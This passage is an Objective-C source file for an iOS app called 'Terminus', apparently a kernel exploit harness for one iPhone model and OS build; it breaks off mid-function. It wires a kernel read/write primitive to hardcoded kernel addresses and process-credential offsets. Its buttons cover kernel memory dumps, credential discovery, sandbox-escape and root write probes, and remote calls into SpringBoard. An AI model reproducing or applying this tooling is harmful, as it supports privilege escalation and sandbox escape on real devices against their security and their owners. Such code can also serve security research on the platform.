#import "krw.h"
#import "kaslr_slide.h"
#import "preflight.h"
#import "rc_compat.h"

extern int frankiesl0p_rc_exctest(void);
extern int frankiesl0p_rc_statetest(void);
extern int frankiesl0p_rc_insttest(void);
extern int frankiesl0p_rc_sbtest(void);
extern int frankiesl0p_rc_roottest(void);
extern int frankiesl0p_rc_recon(void);
extern int rc_run(void (^progress)(NSInteger stage));

#import <UIKit/UIKit.h>
#import <sys/sysctl.h>
#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <string.h>
#import <unistd.h>

// Static addresses for the iPhone15,2 / 24B119 kernel (taken from the
// matching kernel-format IPA); add the KASLR slide for runtime addresses.
static const uint64_t kStaticKernelBase   = 0xfffffff00700c000ULL;
static const uint64_t kStaticKernprocSlot = 0xfffffff007c6f380ULL;
static const uint64_t kStaticGetpidAddr   = 0xfffffff00a70d6ccULL;
static const uint64_t kStaticGetuidAddr   = 0xfffffff00a70d7d0ULL;

// XNU layout offsets (24B119; cross-checked against getpid/getppid/getuid
// disassembly and the matching xnu task/proc/cred headers).
static const uint64_t kProcListPrev  = 0x8;
static const uint64_t kProcPpid      = 0x20;
static const uint64_t kProcProcRo    = 0x18;
static const uint64_t kProcPid       = 0x60;
static const uint64_t kProcRoProPr   = 0x0;
static const uint64_t kProcRoTask    = 0x8;
static const uint64_t kProcRoIdVers  = 0x18;
static const uint64_t kProcRoCsFlags = 0x24;
static const uint64_t kProcRoUCred   = 0x28;
static const uint64_t kCredRef       = 0x10;
static const uint64_t kCredUid       = 0x18;
static const uint64_t kCredRuid      = 0x1c;
static const uint64_t kCredSvuid     = 0x20;
static const uint64_t kCredLabel     = 0x78;

// iOS arm64 uses 16 KiB pages. A read that crosses a page boundary into an
// unmapped neighbour faults inside the kernel -> panic, so never cross one.
static const size_t kPageSpan = 0x4000;
static uint64_t gZoneMapMin = 0;
static uint64_t gZoneMapMax = 0;

static BOOL IsKernelPointer(uint64_t value)
{
    return value >= 0xffff000000000000ULL;
}

static BOOL InZoneRange(uint64_t value)
{
    return gZoneMapMin != 0 && value >= gZoneMapMin && value < gZoneMapMax;
}

static BOOL KReadAt(uint64_t address, void *output, size_t size)
{
    if (size == 0) return YES;
    if ((address & (kPageSpan - 1)) + size > kPageSpan) return NO;
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static BOOL KRead64(uint64_t address, uint64_t *value)
{
    return KReadAt(address, value, sizeof(*value));
}

static BOOL KRead32(uint64_t address, uint32_t *value)
{
    return KReadAt(address, value, sizeof(*value));
}

// Read a span in bounded chunks so one unmapped tail does not fail a whole
// object read.
static BOOL KReadSpan(uint64_t address, uint8_t *output, size_t size)
{
    size_t got = 0;
    while (got < size) {
        size_t chunk = size - got;
        if (chunk > 0x400) chunk = 0x400;
        if (!KReadAt(address + got, output + got, chunk)) return NO;
        got += chunk;
    }
    return YES;
}

static size_t KReadObjectPartial(uint64_t address, uint8_t *output, size_t max)
{
    // Stop at the end of the object's page: the next page may be unmapped.
    size_t room = kPageSpan - (size_t)(address & (kPageSpan - 1));
    if (max > room) max = room;
    size_t got = 0;
    while (got < max) {
        size_t chunk = max - got;
        if (chunk > 0x40) chunk = 0x40;
        if (!KReadAt(address + got, output + got, chunk)) break;
        got += chunk;
    }
    return got;
}

// Validate a doubly-linked queue head (next at +0, prev at +8): every node's
// prev must walk back to the head, the chain must be acyclic, and head.prev
// must be the last node. Returns the node count, or -1 when it does not hold.
static int KQueueCount(uint64_t head, uint64_t *firstNode)
{
    uint64_t next = 0, prev = 0;
    if (!KRead64(head, &next) || !KRead64(head + 8, &prev)) return -1;
    if (!IsKernelPointer(next) || !IsKernelPointer(prev)) return -1;
    if (gZoneMapMin && (!InZoneRange(next) || !InZoneRange(prev))) return -1;
    if (next == head || prev == head) return -1;
    uint64_t chk = 0;
    if (!KRead64(next + 8, &chk) || chk != head) return -1;
    if (!KRead64(prev, &chk) || chk != head) return -1;
    int n = 0;
    uint64_t cur = next;
    uint64_t previous = head;
    while (n < 2048) {
        if (!IsKernelPointer(cur) || cur == head) return -1;
        uint64_t nx = 0, pv = 0;
        if (!KRead64(cur, &nx) || !KRead64(cur + 8, &pv)) return -1;
        if (pv != previous) return -1;
        if (!IsKernelPointer(nx)) return -1;
        if (gZoneMapMin && nx != head && !InZoneRange(nx)) return -1;
        n++;
        previous = cur;
        if (nx == head) break;
        cur = nx;
    }
    if (n == 0 || previous == head || prev != previous) return -1;
    if (firstNode) *firstNode = next;
    return n;
}

static void CollectKextEntry(void *context, const char *entryID,
                             uint64_t vmaddr, uint64_t fileoff,
                             const char *uuid)
{
    NSMutableArray *rows = (__bridge NSMutableArray *)context;
    [rows addObject:@[
        [NSString stringWithUTF8String:entryID] ?: @"?",
        @(vmaddr), @(fileoff),
        [NSString stringWithUTF8String:uuid] ?: @""
    ]];
}

static NSString *BundledKernelcachePath(void)
{
    NSString *res = [[NSBundle mainBundle] resourcePath];
    for (NSString *name in [[NSFileManager defaultManager]
                               contentsOfDirectoryAtPath:res error:nil]) {
        if ([name hasPrefix:@"kernelcache."]) {
            return [res stringByAppendingPathComponent:name];
        }
    }
    return nil;
}

static BOOL ParseHexAddress(NSString *text, uint64_t *value)
{
    NSString *s = [[text stringByTrimmingCharactersInSet:
        [NSCharacterSet whitespaceAndNewlineCharacterSet]] lowercaseString];
    if ([s hasPrefix:@"0x"]) s = [s substringFromIndex:2];
    if (s.length == 0 || s.length > 16) return NO;
    uint64_t result = 0;
    for (NSUInteger i = 0; i < s.length; i++) {
        unichar c = [s characterAtIndex:i];
        uint64_t digit;
        if (c >= '0' && c <= '9') digit = c - '0';
        else if (c >= 'a' && c <= 'f') digit = 10 + (c - 'a');
        else return NO;
        result = (result << 4) | digit;
    }
    *value = result;
    return YES;
}

static NSString *ProbeOpen(NSString *path)
{
    int fd = open(path.UTF8String, O_RDONLY);
    if (fd < 0) {
        return [NSString stringWithFormat:@"open(%@): denied errno=%d (%s)",
                path, errno, strerror(errno)];
    }
    close(fd);
    return [NSString stringWithFormat:@"open(%@): OK", path];
}

static NSString *ProbeDir(NSString *path)
{
    DIR *dir = opendir(path.UTF8String);
    if (!dir) {
        return [NSString stringWithFormat:@"opendir(%@): denied errno=%d (%s)",
                path, errno, strerror(errno)];
    }
    NSMutableArray<NSString *> *names = [NSMutableArray array];
    struct dirent *entry;
    while ((entry = readdir(dir)) && names.count < 4) {
        if (strcmp(entry->d_name, ".") == 0 ||
            strcmp(entry->d_name, "..") == 0) continue;
        NSString *name = [NSString stringWithUTF8String:entry->d_name];
        if (name) [names addObject:name];
    }
    closedir(dir);
    return [NSString stringWithFormat:@"opendir(%@): OK (%lu visible: %@)",
            path, (unsigned long)names.count,
            [names componentsJoinedByString:@", "]];
}

static NSString *ProbeWrite(NSString *path)
{
    int fd = open(path.UTF8String, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) {
        return [NSString stringWithFormat:@"write(%@): denied errno=%d (%s)",
                path, errno, strerror(errno)];
    }
    const char *payload = "Terminus data-only root/sandbox proof\n";
    ssize_t n = write(fd, payload, strlen(payload));
    close(fd);
    if (n <= 0) {
        return [NSString stringWithFormat:@"write(%@): write failed errno=%d",
                path, errno];
    }
    return [NSString stringWithFormat:@"write(%@): OK (%zd bytes)", path, n];
}

static BOOL ProbeDirOK(NSString *path)
{
    DIR *dir = opendir(path.UTF8String);
    if (!dir) return NO;
    closedir(dir);
    return YES;
}

static BOOL ProbeWriteOK(NSString *path)
{
    int fd = open(path.UTF8String, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return NO;
    const char *payload = "Terminus data-only root/sandbox proof\n";
    ssize_t n = write(fd, payload, strlen(payload));
    close(fd);
    return n > 0;
}

static NSString *SystemValue(const char *name)
{
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size < 2) {
        return @"?";
    }

    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) {
        return @"?";
    }
    return [NSString stringWithUTF8String:data.bytes] ?: @"?";
}

@interface TerminusViewController : UIViewController
@property(nonatomic) UITextView *output;
@property(nonatomic) UITextField *peekField;
@property(nonatomic) UIButton *peekButton;
@property(nonatomic) UIButton *pocButton;
@property(nonatomic) UIButton *preflightButton;
@property(nonatomic) UIButton *rcSelfTestButton;
@property(nonatomic) UIButton *rcInstButton;
@property(nonatomic) UIButton *rcSbButton;
@property(nonatomic) UIButton *rcDemoButton;
@property(nonatomic) UIButton *rcRootButton;
@property(nonatomic) UIButton *runButton;
@property(nonatomic) NSMutableArray<NSString *> *pendingLogs;
@property(nonatomic) BOOL logFlushPending;
@property(nonatomic) BOOL running;
@property(nonatomic) BOOL autoStarted;
@property(nonatomic, copy) NSString *logPath;
@end

@implementation TerminusViewController

- (NSString *)headerText
{
    return [NSString stringWithFormat:
        @"Terminus\n%@ / %@\n\nTap RUN TESTS to initialize and verify kernel I/O.\n",
        SystemValue("hw.machine"), SystemValue("kern.osversion")];
}

- (void)viewDidLoad
{
    [super viewDidLoad];
    self.view.backgroundColor = UIColor.blackColor;

    self.output = [UITextView new];
    self.output.translatesAutoresizingMaskIntoConstraints = NO;
    self.output.backgroundColor = UIColor.blackColor;
    self.output.textColor = UIColor.whiteColor;
    self.output.font = [UIFont monospacedSystemFontOfSize:12
                                                   weight:UIFontWeightRegular];
    self.output.editable = NO;
    self.output.alwaysBounceVertical = YES;
    self.output.text = self.headerText;
    self.pendingLogs = [NSMutableArray array];

    // Files-app log export: UIFileSharingEnabled exposes Documents, so the
    // per-run log below can be copied out from Files > On My iPhone >
    // Terminus without a computer.
    NSURL *documents = [[[NSFileManager defaultManager]
        URLsForDirectory:NSDocumentDirectory
               inDomains:NSUserDomainMask] firstObject];
    if (documents) {
        NSString *name = [NSString stringWithFormat:@"terminus-%@-%@.log",
                          SystemValue("hw.machine"),
                          SystemValue("kern.osversion")];
        self.logPath = [[documents URLByAppendingPathComponent:name] path];
    }

    self.peekField = [UITextField new];
    self.peekField.translatesAutoresizingMaskIntoConstraints = NO;
    self.peekField.backgroundColor = [UIColor colorWithWhite:0.12 alpha:1.0];
    self.peekField.textColor = UIColor.whiteColor;
    self.peekField.font = [UIFont monospacedSystemFontOfSize:12
                                                      weight:UIFontWeightRegular];
    self.peekField.placeholder = @"optional kernel address to dump (hex)";
    self.peekField.autocapitalizationType = UITextAutocapitalizationTypeNone;
    self.peekField.autocorrectionType = UITextAutocorrectionTypeNo;
    self.peekField.keyboardType = UIKeyboardTypeASCIICapable;
    self.peekField.returnKeyType = UIReturnKeyDone;
    self.peekField.layer.borderWidth = 1.0;
    self.peekField.layer.borderColor = [UIColor colorWithWhite:0.3 alpha:1.0].CGColor;
    self.peekField.layer.cornerRadius = 4.0;
    self.peekField.leftView = [[UIView alloc] initWithFrame:CGRectMake(0, 0, 8, 8)];
    self.peekField.leftViewMode = UITextFieldViewModeAlways;
    self.peekField.rightView = [[UIView alloc] initWithFrame:CGRectMake(0, 0, 8, 8)];
    self.peekField.rightViewMode = UITextFieldViewModeAlways;

    self.peekButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.peekButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.peekButton.backgroundColor = [UIColor colorWithRed:0.15 green:0.35 blue:0.55 alpha:1.0];
    self.peekButton.tintColor = UIColor.whiteColor;
    self.peekButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                                weight:UIFontWeightSemibold];
    [self.peekButton setTitle:@"KERNEL PEEK (READ-ONLY)" forState:UIControlStateNormal];
    [self.peekButton addTarget:self action:@selector(runPeek)
              forControlEvents:UIControlEventTouchUpInside];

    self.pocButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.pocButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.pocButton.backgroundColor = [UIColor colorWithRed:0.45 green:0.25 blue:0.12 alpha:1.0];
    self.pocButton.tintColor = UIColor.whiteColor;
    self.pocButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                               weight:UIFontWeightSemibold];
    [self.pocButton setTitle:@"CRED DISCOVERY (READ-ONLY)" forState:UIControlStateNormal];
    [self.pocButton addTarget:self action:@selector(runPoc)
             forControlEvents:UIControlEventTouchUpInside];

    self.preflightButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.preflightButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.preflightButton.backgroundColor = [UIColor colorWithRed:0.16 green:0.42 blue:0.30 alpha:1.0];
    self.preflightButton.tintColor = UIColor.whiteColor;
    self.preflightButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                                    weight:UIFontWeightSemibold];
    [self.preflightButton setTitle:@"REMOTE CALL PREFLIGHT (READ-ONLY)" forState:UIControlStateNormal];
    [self.preflightButton addTarget:self action:@selector(runRemoteCallPreflight)
                   forControlEvents:UIControlEventTouchUpInside];

    self.rcSelfTestButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.rcSelfTestButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.rcSelfTestButton.backgroundColor = [UIColor colorWithRed:0.45 green:0.25 blue:0.10 alpha:1.0];
    self.rcSelfTestButton.tintColor = UIColor.whiteColor;
    self.rcSelfTestButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                                       weight:UIFontWeightSemibold];
    [self.rcSelfTestButton setTitle:@"RC STATETEST (OWN TASK)" forState:UIControlStateNormal];
    [self.rcSelfTestButton addTarget:self action:@selector(runRemoteCallSelfTest)
                    forControlEvents:UIControlEventTouchUpInside];

    self.rcInstButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.rcInstButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.rcInstButton.backgroundColor = [UIColor colorWithRed:0.45 green:0.10 blue:0.10 alpha:1.0];
    self.rcInstButton.tintColor = UIColor.whiteColor;
    self.rcInstButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                                    weight:UIFontWeightSemibold];
    [self.rcInstButton setTitle:@"RC INSTTEST (OWN TASK)" forState:UIControlStateNormal];
    [self.rcInstButton addTarget:self action:@selector(runRemoteCallInstTest)
                forControlEvents:UIControlEventTouchUpInside];

    self.rcSbButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.rcSbButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.rcSbButton.backgroundColor = [UIColor colorWithRed:0.30 green:0.15 blue:0.45 alpha:1.0];
    self.rcSbButton.tintColor = UIColor.whiteColor;
    self.rcSbButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                                  weight:UIFontWeightSemibold];
    [self.rcSbButton setTitle:@"RC SBTEST (SPRINGBOARD)" forState:UIControlStateNormal];
    [self.rcSbButton addTarget:self action:@selector(runRemoteCallSbTest)
              forControlEvents:UIControlEventTouchUpInside];

    self.rcDemoButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.rcDemoButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.rcDemoButton.backgroundColor = [UIColor colorWithRed:0.10 green:0.35 blue:0.35 alpha:1.0];
    self.rcDemoButton.tintColor = UIColor.whiteColor;
    self.rcDemoButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                                    weight:UIFontWeightSemibold];
    [self.rcDemoButton setTitle:@"RC DEMO (SB OVERLAY)" forState:UIControlStateNormal];
    [self.rcDemoButton addTarget:self action:@selector(runRemoteCallDemo)
                forControlEvents:UIControlEventTouchUpInside];

    self.rcRootButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.rcRootButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.rcRootButton.backgroundColor = [UIColor colorWithRed:0.10 green:0.28 blue:0.18 alpha:1.0];
    self.rcRootButton.tintColor = UIColor.whiteColor;
    self.rcRootButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                                    weight:UIFontWeightSemibold];
    [self.rcRootButton setTitle:@"RC RECON (READ ONLY)" forState:UIControlStateNormal];
    [self.rcRootButton addTarget:self action:@selector(runRemoteCallRecon)
                forControlEvents:UIControlEventTouchUpInside];

    self.runButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.runButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.runButton.backgroundColor = UIColor.whiteColor;
    self.runButton.tintColor = UIColor.blackColor;
    self.runButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                               weight:UIFontWeightSemibold];
    [self.runButton setTitle:@"RUN TESTS" forState:UIControlStateNormal];
    [self.runButton addTarget:self action:@selector(run)
             forControlEvents:UIControlEventTouchUpInside];

    [self.view addSubview:self.output];
    [self.view addSubview:self.peekField];
    [self.view addSubview:self.peekButton];
    [self.view addSubview:self.pocButton];
    [self.view addSubview:self.preflightButton];
    [self.view addSubview:self.rcSelfTestButton];
    [self.view addSubview:self.rcInstButton];
    [self.view addSubview:self.rcSbButton];
    [self.view addSubview:self.rcDemoButton];
    [self.view addSubview:self.rcRootButton];
    [self.view addSubview:self.runButton];
    UILayoutGuide *safe = self.view.safeAreaLayoutGuide;
    [NSLayoutConstraint activateConstraints:@[
        [self.output.topAnchor constraintEqualToAnchor:safe.topAnchor],
        [self.output.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor
                                                  constant:12],
        [self.output.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor
                                                   constant:-12],
        [self.output.bottomAnchor constraintEqualToAnchor:self.peekField.topAnchor
                                                 constant:-8],
        [self.peekField.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.peekField.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.peekField.heightAnchor constraintEqualToConstant:34],
        [self.peekField.bottomAnchor constraintEqualToAnchor:self.peekButton.topAnchor
                                                   constant:-8],
        [self.peekButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.peekButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.peekButton.heightAnchor constraintEqualToConstant:44],
        [self.peekButton.bottomAnchor constraintEqualToAnchor:self.pocButton.topAnchor
                                                    constant:-8],
        [self.pocButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.pocButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.pocButton.heightAnchor constraintEqualToConstant:44],
        [self.pocButton.bottomAnchor constraintEqualToAnchor:self.preflightButton.topAnchor
                                                   constant:-8],
        [self.preflightButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.preflightButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.preflightButton.heightAnchor constraintEqualToConstant:44],
        [self.preflightButton.bottomAnchor constraintEqualToAnchor:self.rcSelfTestButton.topAnchor
                                                          constant:-8],
        [self.rcSelfTestButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.rcSelfTestButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.rcSelfTestButton.heightAnchor constraintEqualToConstant:44],
        [self.rcSelfTestButton.bottomAnchor constraintEqualToAnchor:self.rcInstButton.topAnchor
                                                           constant:-8],
        [self.rcInstButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.rcInstButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.rcInstButton.heightAnchor constraintEqualToConstant:44],
        [self.rcInstButton.bottomAnchor constraintEqualToAnchor:self.rcSbButton.topAnchor
                                                       constant:-8],
        [self.rcSbButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.rcSbButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.rcSbButton.heightAnchor constraintEqualToConstant:44],
        [self.rcSbButton.bottomAnchor constraintEqualToAnchor:self.rcDemoButton.topAnchor
                                                     constant:-8],
        [self.rcDemoButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.rcDemoButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.rcDemoButton.heightAnchor constraintEqualToConstant:44],
        [self.rcDemoButton.bottomAnchor constraintEqualToAnchor:self.rcRootButton.topAnchor
                                                        constant:-8],
        [self.rcRootButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.rcRootButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.rcRootButton.heightAnchor constraintEqualToConstant:44],
        [self.rcRootButton.bottomAnchor constraintEqualToAnchor:self.runButton.topAnchor
                                                        constant:-8],
        [self.runButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.runButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.runButton.bottomAnchor constraintEqualToAnchor:safe.bottomAnchor
                                                    constant:-10],
        [self.runButton.heightAnchor constraintEqualToConstant:44],
    ]];
}

- (void)viewDidAppear:(BOOL)animated
{
    [super viewDidAppear:animated];
    if (self.autoStarted ||
        ![NSProcessInfo.processInfo.arguments containsObject:@"--auto"]) {
        return;
    }
    self.autoStarted = YES;
    [self run];
}

- (void)resetLogFile
{
    if (!self.logPath) return;
    NSDateFormatter *formatter = [NSDateFormatter new];
    formatter.dateFormat = @"yyyy-MM-dd HH:mm:ss ZZZ";
    NSString *head = [NSString stringWithFormat:@"%@started: %@\n",
                      self.headerText,
                      [formatter stringFromDate:[NSDate date]]];
    [head writeToFile:self.logPath
           atomically:YES
             encoding:NSUTF8StringEncoding
                error:nil];
}

- (void)appendLogFile:(NSString *)line
{
    if (!self.logPath || !line.length) return;
    @synchronized (self.logPath) {
        NSData *data = [[line stringByAppendingString:@"\n"]
            dataUsingEncoding:NSUTF8StringEncoding];
        if (!data.length) return;
        int fd = open(self.logPath.fileSystemRepresentation,
                      O_WRONLY | O_CREAT | O_APPEND, 0644);
        if (fd < 0) return;
        const uint8_t *bytes = (const uint8_t *)data.bytes;
        size_t remaining = data.length;
        while (remaining > 0) {
            ssize_t n = write(fd, bytes, remaining);
            if (n <= 0) break;
            bytes += n;
            remaining -= (size_t)n;
        }
        fsync(fd);
        close(fd);
    }
}

// Synchronous, per-line append used while a kernel write or read is in
// flight: if a step ever panics, the log already contains everything up
// to that step instead of relying on a delayed UI flush.
- (void)appendDurable:(NSString *)line
{
    [self appendLogFile:line];
}

- (void)appendUIOnly:(NSString *)line
{
    if (!line.length) return;
    dispatch_async(dispatch_get_main_queue(), ^{
        self.output.text = [self.output.text stringByAppendingFormat:@"%@\n", line];
        [self.output scrollRangeToVisible:NSMakeRange(self.output.text.length, 0)];
    });
}

- (void)appendNow:(NSString *)line
{
    self.output.text = [self.output.text stringByAppendingFormat:@"%@\n", line];
    [self.output scrollRangeToVisible:NSMakeRange(self.output.text.length, 0)];
    [self appendLogFile:line];
}

- (void)flushLogs
{
    if (!self.pendingLogs.count) return;
    [self appendNow:[self.pendingLogs componentsJoinedByString:@"\n"]];
    [self.pendingLogs removeAllObjects];
}

- (void)append:(NSString *)line
{
    if (!line.length) return;
    dispatch_async(dispatch_get_main_queue(), ^{
        [self flushLogs];
        [self appendNow:line];
    });
}

- (void)appendLog:(NSString *)line
{
    if (!line.length) return;
    dispatch_async(dispatch_get_main_queue(), ^{
        [self.pendingLogs addObject:line];
        if (self.logFlushPending) return;
        self.logFlushPending = YES;
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 250 * NSEC_PER_MSEC),
                       dispatch_get_main_queue(), ^{
            self.logFlushPending = NO;
            [self flushLogs];
        });
    });
}

- (void)appendStage:(NSString *)title
{
    [self append:[NSString stringWithFormat:@"\n== %@ ==", title]];
}

- (void)setRunTitle:(NSString *)title
{
    dispatch_async(dispatch_get_main_queue(), ^{
        [self.runButton setTitle:title forState:UIControlStateNormal];
    });
}

- (void)finish:(int)status
{
    dispatch_async(dispatch_get_main_queue(), ^{
        [self appendNow:[NSString stringWithFormat:
            @"\n== RESULT: %@ (status %d) ==",
            status == KRWStatusOK ? @"PASS" : @"FAIL", status]];
        self.running = NO;
        self.runButton.enabled = status != KRWStatusOK;
        self.peekButton.enabled = YES;
        self.pocButton.enabled = YES;
        self.preflightButton.enabled = YES;
        self.rcSelfTestButton.enabled = YES;
        self.rcInstButton.enabled = YES;
        self.rcSbButton.enabled = YES;
        self.rcDemoButton.enabled = YES;
        self.rcRootButton.enabled = YES;
        [self.runButton setTitle:status == KRWStatusOK ? @"PASS" : @"TRY AGAIN"
                         forState:UIControlStateNormal];
    });
}

- (void)setAllButtonsEnabled:(BOOL)enabled
{
    dispatch_async(dispatch_get_main_queue(), ^{
        self.runButton.enabled = enabled;
        self.peekButton.enabled = enabled;
        self.pocButton.enabled = enabled;
        self.preflightButton.enabled = enabled;
        self.rcSelfTestButton.enabled = enabled;
        self.rcInstButton.enabled = enabled;
        self.rcSbButton.enabled = enabled;
        self.rcDemoButton.enabled = enabled;
        self.rcRootButton.enabled = enabled;
    });
}

- (void)writeReportFile:(NSArray<NSString *> *)lines name:(NSString *)name
{
    NSURL *documents = [[[NSFileManager defaultManager]
        URLsForDirectory:NSDocumentDirectory
               inDomains:NSUserDomainMask] firstObject];
    if (!documents) return;
    NSString *path = [[documents URLByAppendingPathComponent:name] path];
    [[lines componentsJoinedByString:@"\n"] writeToFile:path atomically:YES
        encoding:NSUTF8StringEncoding error:nil];
}

- (int)ensureReadyWithLogger:(krw_log_block_t)logger
{
    if (krw_is_ready()) return KRWStatusOK;
    int status = krw_init(logger);
    if (status == KRWStatusSlideStaged) status = krw_init(logger);
    return status;
}

- (void)finishExternal:(NSString *)label status:(int)status
{
    dispatch_async(dispatch_get_main_queue(), ^{
        [self flushLogs];
        [self appendNow:[NSString stringWithFormat:
            @"\n== %@ RESULT: %@ (status %d) ==", label,
            status == KRWStatusOK ? @"PASS" : @"FAIL", status]];
        self.running = NO;
        self.runButton.enabled = YES;
        self.peekButton.enabled = YES;
        self.pocButton.enabled = YES;
        self.preflightButton.enabled = YES;
        self.rcSelfTestButton.enabled = YES;
        self.rcInstButton.enabled = YES;
        self.rcSbButton.enabled = YES;
        self.rcDemoButton.enabled = YES;
        self.rcRootButton.enabled = YES;
        [self.runButton setTitle:@"RUN TESTS" forState:UIControlStateNormal];
    });
}

- (void)runPeek
{
    if (self.running) return;
    self.running = YES;
    [self setAllButtonsEnabled:NO];
    NSString *addressText = self.peekField.text ?: @"";
    self.output.text = self.headerText;
    [self resetLogFile];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableArray<NSString *> *report = [NSMutableArray array];
        void (^emit)(NSString *) = ^(NSString *line) {
            [report addObject:line];
            [self appendDurable:line];
            [self appendUIOnly:line];
        };
        krw_log_block_t logger = ^(NSString *line) { [self appendLog:line]; };
        emit(@"== KERNEL PEEK ==");
        int status = [self ensureReadyWithLogger:logger];
        if (status != KRWStatusOK) {
            emit([NSString stringWithFormat:@"init failed: %@",
                  krw_last_error() ?: @"unknown"]);
            [self writeReportFile:report name:@"kernel-peek.txt"];
            [self finishExternal:@"KERNEL PEEK" status:status];
            return;
        }
        KRWInfo info = krw_info();
        uint64_t slide = info.kernelSlide;
        emit([NSString stringWithFormat:@"kernel base=%#llx slide=%#llx",
              info.kernelBase, slide]);

        // Zone map range from zone_info.zi_map_range (static address derived
        // from the 24B119 kernelcache; proven by the 24 GiB read). One 16-byte
        // read; used to keep candidate pointer dereferences inside the zone map.
        {
            const uint64_t kStaticZoneMapRange = 0xfffffff007bcb090ULL;
            uint64_t zmAddr = kStaticZoneMapRange + slide;
            uint64_t zmin = 0, zmax = 0;
            if (KRead64(zmAddr, &zmin) && KRead64(zmAddr + 8, &zmax) &&
                IsKernelPointer(zmin) && zmax > zmin) {
                gZoneMapMin = zmin;
                gZoneMapMax = zmax;
            }
        }

        BOOL bulk = (krw_kread_bulk_session_begin() == KRWStatusOK);
        emit(bulk ? @"read mode: acknowledged bulk cache"
                  : @"read mode: sealed single reads (slow)");

        // 1) live Mach-O header at the kernel base
        uint8_t hdr[32] = {0};
        if (KReadAt(info.kernelBase, hdr, sizeof(hdr))) {
            uint32_t magic = 0, cputype = 0, cpusubtype = 0, filetype = 0;
            uint32_t ncmds = 0, sizeofcmds = 0, flags = 0;
            memcpy(&magic, hdr + 0, 4);
            memcpy(&cputype, hdr + 4, 4);
            memcpy(&cpusubtype, hdr + 8, 4);
            memcpy(&filetype, hdr + 12, 4);
            memcpy(&ncmds, hdr + 16, 4);
            memcpy(&sizeofcmds, hdr + 20, 4);
            memcpy(&flags, hdr + 24, 4);
            emit([NSString stringWithFormat:
                @"mach_header magic=%#x cputype=%#x cpusubtype=%#x filetype=%u ncmds=%u sizeofcmds=%u flags=%#x",
                magic, cputype, cpusubtype, filetype, ncmds, sizeofcmds, flags]);
        } else {
            emit(@"mach_header read FAILED");
        }

        // 2) fixed segment layout derived from the 24B119 kernelcache
        struct { const char *name; uint64_t va; uint64_t size; const char *prot; } segs[] = {
            {"__TEXT",        0xfffffff00700c000ULL, 0xfc000,  "r-x"},
            {"__TEXT_EXEC",   0xfffffff00a1a8000ULL, 0x89c000, "r-x"},
            {"__DATA_CONST",  0xfffffff007bbc000ULL, 0xd4000,  "r--"},
            {"__DATA_SPTM",   0xfffffff00ac90000ULL, 0x4c000,  "r--"},
            {"__DATA",        0xfffffff00ace4000ULL, 0xd4000,  "rw-"},
            {"__BOOTDATA",    0xfffffff00adb8000ULL, 0x44000,  "rw-"},
            {"__LINKEDIT",    0xfffffff00af3c000ULL, 0x65f51,  "r--"},
        };
        emit(@"segments (layout from bundled kernelcache):");
        for (size_t i = 0; i < sizeof(segs) / sizeof(segs[0]); i++) {
            uint64_t rva = segs[i].va - kStaticKernelBase + info.kernelBase;
